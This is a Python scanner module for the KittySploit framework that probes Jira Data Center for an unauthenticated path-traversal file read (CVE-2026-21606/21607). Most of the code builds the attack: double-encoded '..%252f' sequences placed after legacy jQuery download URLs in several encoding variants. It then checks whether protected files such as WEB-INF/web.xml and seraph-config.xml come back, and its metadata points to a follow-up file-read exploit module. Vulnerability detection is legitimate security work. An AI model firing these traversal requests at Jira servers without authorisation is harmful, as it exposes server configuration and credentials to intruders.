#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-21606 / CVE-2026-21607 — Jira DC legacy jQuery servlet forward file read."""

from __future__ import annotations

import hashlib

from kittysploit import *
from lib.protocols.http.http_client import Http_client

LEGACY_URLS = {
    "resources": "/download/resources/com.atlassian.plugins.jquery:jquery/jquery.js",
    "batch": (
        "/download/batch/com.atlassian.plugins.jquery:jquery/"
        "com.atlassian.plugins.jquery:jquery.js"
    ),
}

VARIANTS = {
    "plain": ("/", 5),
    "param": (";a/", 5),
    "question": ("%253F/", 5),
    "hash": ("%2523/", 5),
    "semicolon": ("%253B/", 5),
    "pad": (None, 0),
}

DEFAULT_FILE = "WEB-INF/web.xml"
DEFAULT_PAD = 7800
DEFAULT_SEGMENT = 1400

MARKERS = (
    ("web.xml", b"<web-app"),
    ("seraph-config.xml", b"<security-config"),
    ("entityengine.xml", b"<entity-engine"),
    ("jira-application.properties", b"# Do not modify"),
    ("jpm.xml", b"<jira-properties"),
    ('package.json', b'"name":'),
)


class Module(Scanner, Http_client):
    __info__ = {
        "name": "Jira CVE-2026-21606 legacy jQuery LFI detect",
        "description": (
            "Detects unauthenticated arbitrary file read in Jira Software Data Center "
            "10.3.26 / 11.3.12 via issue-collector Legacy jQuery provider servlet "
            "forward and double-encoded ..%252f traversal."
        ),
        "author": ["KittySploit Team"],
        "severity": "critical",
        "cve": ["CVE-2026-21606", "CVE-2026-21607"],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2026-21606",
            "https://nvd.nist.gov/vuln/detail/CVE-2026-21607",
        ],
        "tags": [
            "web",
            "scanner",
            "jira",
            "atlassian",
            "lfi",
            "unauth",
            "cve-2026-21606",
            "cve-2026-21607",
        ],
        "agent": {
            "risk": "active",
            "effects": ["network_probe", "active_exploitation"],
            "expected_requests": 8,
            "reversible": True,
            "approval_required": True,
            "produces": ["risk_signals", "exploit_paths"],
            "chain": {
                "suggested_followups": [
                    "auxiliary/admin/http/jira_cve_2026_21606_file_read",
                    "scanner/http/jira_detect",
                ],
            },
        },
    }

    legacy_key = OptString("resources", "Legacy jQuery URL key (resources|batch)", False)
    probe_file = OptString(DEFAULT_FILE, "File under webapp root to verify read", False, advanced=True)
    pad = OptInteger(DEFAULT_PAD, "Inert bytes for pad variant", False, advanced=True)
    segment = OptInteger(DEFAULT_SEGMENT, "Bytes per pad segment", False, advanced=True)
    skip_pad = OptBool(True, "Skip long pad variant during scan", False, advanced=True)

    @staticmethod
    def _encode_target(target: str) -> str:
        out: list[str] = []
        for byte in target.strip("/").encode("utf-8"):
            ch = chr(byte)
            if (ch.isascii() and ch.isalnum()) or ch in "-._~":
                out.append(ch)
            else:
                out.append("%%25%02X" % byte)
        return "".join(out)

    @classmethod
    def _exploit_path(
        cls,
        legacy: str,
        variant: str,
        pad: int,
        segment: int,
        target: str,
    ) -> str:
        prefix, hops = VARIANTS[variant]
        if prefix is None:
            full, rest = divmod(max(int(pad), 1), max(int(segment), 1))
            segments = ["A" * int(segment)] * full + (["A" * rest] if rest else [])
            prefix = "/%s/" % "/".join(segments)
            hops = 5 + len(segments)
        return "%s%s%s%s" % (
            legacy,
            prefix,
            "..%252f" * hops,
            cls._encode_target(target),
        )

    @staticmethod
    def _marker_for(target: str) -> bytes | None:
        for suffix, marker in MARKERS:
            if target.endswith(suffix):
                return marker
        return None

    def _legacy_path(self, key: str | None = None) -> str:
        base = (self.path or "/").rstrip("/")
        legacy_key = key if key is not None else str(self.legacy_key or "resources").strip()
        if legacy_key not in LEGACY_URLS:
            legacy_key = "resources"
        return f"{base}{LEGACY_URLS[legacy_key]}"

    def _judge(
        self,
        status: int,
        body: bytes,
        target: str,
        control_sha: str | None,
    ) -> str | None:
        if status == 403:
            return None
        if status != 200:
            return "not-vulnerable"
        digest = hashlib.sha256(body).hexdigest()
        if control_sha and digest == control_sha:
            return "not-vulnerable"
        marker = self._marker_for(target)
        if marker is None:
            return None
        if marker not in body:
            return None
        return "vulnerable"

    def _probe(
        self,
        variant: str,
        target: str,
        control_sha: str | None,
        legacy_key: str,
    ) -> bool:
        legacy = self._legacy_path(legacy_key)
        path = self._exploit_path(
            legacy,
            variant,
            int(self.pad or DEFAULT_PAD),
            int(self.segment or DEFAULT_SEGMENT),
            target,
        )
        r = self.http_request("GET", path, allow_redirects=False)
        if not r:
            return False
        status = int(r.status_code or 0)
        body = r.content or b""
        verdict = self._judge(status, body, target, control_sha)
        if verdict == "vulnerable":
            self.set_info(
                severity="critical",
                cve="CVE-2026-21606",
                reason="Jira legacy jQuery forward read WEB-INF content",
                variant=variant,
                legacy_key=legacy_key,
                probe_file=target,
                confidence="high",
            )
            return True
        if verdict == "not-vulnerable":
            return False
        if status not in (200, 403) and target != DEFAULT_FILE:
            fallback = self._exploit_path(
                legacy,
                variant,
                int(self.pad or DEFAULT_PAD),
                int(self.segment or DEFAULT_SEGMENT),
                DEFAULT_FILE,
            )
            probe = self.http_request("GET", fallback, allow_redirects=False)
            if (
                probe
                and int(probe.status_code or 0) == 200
                and b"<web-app" in (probe.content or b"")
            ):
                self.set_info(
                    severity="critical",
                    cve="CVE-2026-21606",
                    reason=f"Traversal confirmed; {target} not returned (HTTP {status})",
                    variant=variant,
                    legacy_key=legacy_key,
                    probe_file=target,
                    confidence="high",
                )
                return True
        return False

    def run(self):
        target = str(self.probe_file or DEFAULT_FILE).strip() or DEFAULT_FILE
        order = ("plain", "param", "question", "hash", "semicolon")
        if not self._to_bool(self.skip_pad):
            order = (*order, "pad")

        keys = [str(self.legacy_key or "resources").strip()]
        if keys[0] not in LEGACY_URLS:
            keys[0] = "resources"
        for alt in LEGACY_URLS:
            if alt not in keys:
                keys.append(alt)

        for legacy_key in keys:
            control = self.http_request(
                "GET", self._legacy_path(legacy_key), allow_redirects=False
            )
            control_sha = None
            if control and int(control.status_code or 0) == 200:
                control_sha = hashlib.sha256(control.content or b"").hexdigest()
            for variant in order:
                if self._probe(variant, target, control_sha, legacy_key):
                    return True
        return False